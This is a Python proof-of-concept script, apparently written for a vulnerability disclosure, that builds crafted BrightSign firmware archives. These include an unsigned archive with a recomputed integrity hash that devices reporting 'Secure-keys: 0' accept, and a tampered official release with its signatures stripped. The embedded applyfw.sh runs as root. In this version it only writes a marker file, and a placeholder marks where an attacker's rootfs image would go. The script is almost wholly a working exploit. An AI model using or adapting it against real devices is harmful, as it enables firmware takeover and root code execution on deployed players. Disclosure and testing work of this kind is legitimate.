#!/usr/bin/env python3
"""Build the PoC .bsfw archives for CVE report B07-14 (needs bsfw.py next to this file).

usage: build_poc.py <out_dir> <original.bsfw>

The vendor updater hashes every member except hash_*/sig_* and compares the result
with hash_sha256v.  The hash is therefore no secret: an attacker recomputes it.
What the attacker cannot produce is a sig_* member that verifies under the BrightSign
RSA key -- and does not need to, because an archive without any sig_* member is
accepted when /proc/boardid reports "Secure-keys: 0".

  unsigned-poc.bsfw   attacker payload, recomputed hash_sha256v, NO sig_* member
  badhash-poc.bsfw    same payload, hash_sha256v deliberately wrong (control: the
                      integrity digest is still enforced)
  fakesig-poc.bsfw    same payload, recomputed hash, plus a garbage sig_1v (control: a
                      present-but-invalid signature is rejected even on insecure devices)
  tampered-original.bsfw  the vendor's own signed archive with ONE payload byte flipped
                      (control: tampering a signed archive is detected by the hash)
  patched-official-nosig.bsfw    the same flipped release with hash_sha256v recomputed and
                      the sig_* members removed -> accepted when Secure-keys is 0
  patched-official-stalesig.bsfw the same flipped release with hash_sha256v recomputed but
                      the (now invalid) signatures kept -> rejected by the RSA check
"""
import os
import sys

sys.dont_write_bytecode = True               # keep poc/ free of __pycache__
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import bsfw  # noqa: E402

APPLYFW = b"""#!/bin/sh
# applyfw.sh taken from an UNSIGNED .bsfw (CVE report B07-14 PoC).
# check-for-update copies this member to /var/run/apply-firmware-update.sh (root-owned,
# executable: open() mode 0777 & ~umask) and executes it as root once the archive
# has been accepted.
echo "PWNED: applyfw.sh from an UNSIGNED .bsfw was executed" > /var/run/pwned_marker
echo "argv: $0 $*" >> /var/run/pwned_marker
echo "uid=$(id -u) machine=$(uname -m)" >> /var/run/pwned_marker
"""

PAYLOAD = [
    ("applyfw.sh", APPLYFW),
    ("info_format", b"1\n"),
    ("info_machine", b"malibu-b\n"),
    ("info_vendor", b"brightsign\n"),
    ("info_version", b"8.2.99\n"),
    # a real attacker replaces this with a rootfs/kernel/bootloader image of his choice;
    # a short placeholder is enough to demonstrate the missing authorization check.
    ("v_ma_rootfs", b"ATTACKER-CONTROLLED ROOTFS IMAGE\n" * 16),
]


def build(out_dir, original):
    os.makedirs(out_dir, exist_ok=True)
    good = bsfw.framed_digest([(n, 0, d) for n, d in PAYLOAD]).hex()
    out = {}
    out["unsigned-poc.bsfw"] = PAYLOAD + [("hash_sha256v", good.encode() + b"\n")]
    out["badhash-poc.bsfw"] = PAYLOAD + [("hash_sha256v", b"00" * 32 + b"\n")]
    out["fakesig-poc.bsfw"] = PAYLOAD + [("hash_sha256v", good.encode() + b"\n"),
                                         ("sig_1v", bytes(range(256)))]
    for name, members in out.items():
        with open(os.path.join(out_dir, name), "wb") as f:
            f.write(bsfw.build_ar(members))
        print("wrote %-24s %7d bytes  members: %s" % (
            name, os.path.getsize(os.path.join(out_dir, name)), " ".join(n for n, _ in members)))
    # tampered copy of the genuine, signed release: ONE payload byte flipped
    blob = bytearray(open(original, "rb").read())
    members = bsfw.read_ar(original)
    name, off, data = next(m for m in members if m[0] == "info_version")
    assert data == b"8.2.82\n", data
    pos = off + 60 + 2                     # 3rd byte of the member data
    assert blob[pos] == ord("2"), blob[pos]
    blob[pos] = ord("9")                   # "8.2.82" -> "8.2.92"; hash and signatures left stale
    with open(os.path.join(out_dir, "tampered-original.bsfw"), "wb") as f:
        f.write(blob)
    print("wrote %-28s %7d bytes  (member %s at ar offset %d+60: byte 3 changed)" % (
        "tampered-original.bsfw", len(blob), name, off))
    # same tampered release, but the attacker recomputes hash_sha256v ...
    patched = [(n, 0, b"8.2.92\n" if n == "info_version" else d) for n, _o, d in members]
    new_hash = bsfw.framed_digest(patched).hex()
    fixed = [(n, 0, new_hash.encode() + b"\n" if n == "hash_sha256v" else d) for n, o, d in patched]
    # ... and removes the signatures (accepted on devices with Secure-keys: 0)
    nosig = [(n, d) for n, _o, d in fixed if not n.startswith("sig_")]
    with open(os.path.join(out_dir, "patched-official-nosig.bsfw"), "wb") as f:
        f.write(bsfw.build_ar(nosig))
    print("wrote %-28s %7d bytes  (tampered release, hash_sha256v recomputed, sig_* removed)" % (
        "patched-official-nosig.bsfw", os.path.getsize(os.path.join(out_dir, "patched-official-nosig.bsfw"))))
    # ... or keeps the now invalid signatures (rejected on devices with Secure-keys: 1)
    with open(os.path.join(out_dir, "patched-official-stalesig.bsfw"), "wb") as f:
        f.write(bsfw.build_ar([(n, d) for n, _o, d in fixed]))
    print("wrote %-28s %7d bytes  (tampered release, hash_sha256v recomputed, stale sig_* kept)" % (
        "patched-official-stalesig.bsfw", os.path.getsize(os.path.join(out_dir, "patched-official-stalesig.bsfw"))))
    print("attacker-recomputed hash_sha256v: minimal PoC %s, patched release %s" % (good, new_hash))


if __name__ == "__main__":
    build(sys.argv[1], sys.argv[2])
